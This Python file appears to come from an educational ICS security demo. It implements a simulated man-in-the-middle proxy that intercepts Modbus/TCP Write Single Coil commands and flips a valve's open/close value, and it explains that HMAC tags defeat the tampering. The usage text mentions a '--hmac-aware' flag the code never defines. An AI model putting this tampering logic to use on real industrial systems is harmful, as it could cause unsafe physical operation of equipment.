"""
mitm_proxy.py

Simulates a Man-in-the-Middle attacker. In a real attack this position
would typically be achieved via ARP spoofing on the local industrial LAN;
here it is simulated directly at the TCP level: the HMI is configured to
send to the proxy's port instead of the PLC's port, and the proxy relays
(and tampers with) traffic before forwarding it to the real PLC.

The proxy does NOT know the shared HMAC key. It can still flip bytes in
the ADU (e.g. change 'close' to 'open'), but if the message is HMAC-wrapped,
the tampered ADU will no longer match its tag and the PLC will reject it.

Usage:
    python3 mitm_proxy.py --tamper
    python3 mitm_proxy.py --tamper --hmac-aware   (still can't forge a valid tag -- included for completeness)
"""

import argparse
import socket
import time

from common import config

# Offset of the 2-byte coil value field within a Write Single Coil ADU
# (MBAP header = 6 bytes, unit id = 1 byte, function code = 1 byte,
#  coil address = 2 bytes) -> value starts at byte offset 10
VALUE_OFFSET = 10
VALUE_LENGTH = 2

COIL_ON = b"\xff\x00"
COIL_OFF = b"\x00\x00"


def log(msg: str) -> None:
    ts = time.strftime("%H:%M:%S")
    print(f"[{ts}] [MITM] {msg}", flush=True)


def tamper(message: bytes) -> bytes:
    """
    Flips the valve command: if the original message said 'close' (0x0000),
    change it to 'open' (0xFF00), and vice versa. This modifies only the
    ADU portion; any trailing HMAC tag is left untouched (the attacker
    cannot recompute a valid tag without the shared key).
    """
    original_value = message[VALUE_OFFSET:VALUE_OFFSET + VALUE_LENGTH]
    new_value = COIL_ON if original_value == COIL_OFF else COIL_OFF

    tampered = (
        message[:VALUE_OFFSET]
        + new_value
        + message[VALUE_OFFSET + VALUE_LENGTH:]
    )

    log(f"Intercepted command. Flipped coil value {original_value.hex()} -> {new_value.hex()}")
    return tampered


def run_proxy(do_tamper: bool):
    log(f"Starting MITM proxy on {config.HOST}:{config.PROXY_PORT} "
        f"-> forwarding to real PLC at {config.HOST}:{config.PLC_PORT}")
    log(f"Tampering is {'ENABLED' if do_tamper else 'DISABLED (pass-through only)'}")

    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    sock.bind((config.HOST, config.PROXY_PORT))
    sock.listen(128)

    try:
        while True:
            conn, addr = sock.accept()
            with conn:
                data = conn.recv(4096)
                if not data:
                    continue

                log(f"Received {len(data)} bytes from HMI")
                outgoing = tamper(data) if do_tamper else data

                with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as forward:
                    forward.connect((config.HOST, config.PLC_PORT))
                    forward.sendall(outgoing)
                log("Forwarded to PLC")
    except KeyboardInterrupt:
        log("Shutting down.")
    finally:
        sock.close()


if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="Simulated MITM proxy attacking Modbus/TCP traffic")
    parser.add_argument("--tamper", action="store_true",
                         help="Actively flip the valve command instead of passively relaying it")
    args = parser.parse_args()
    run_proxy(args.tamper)
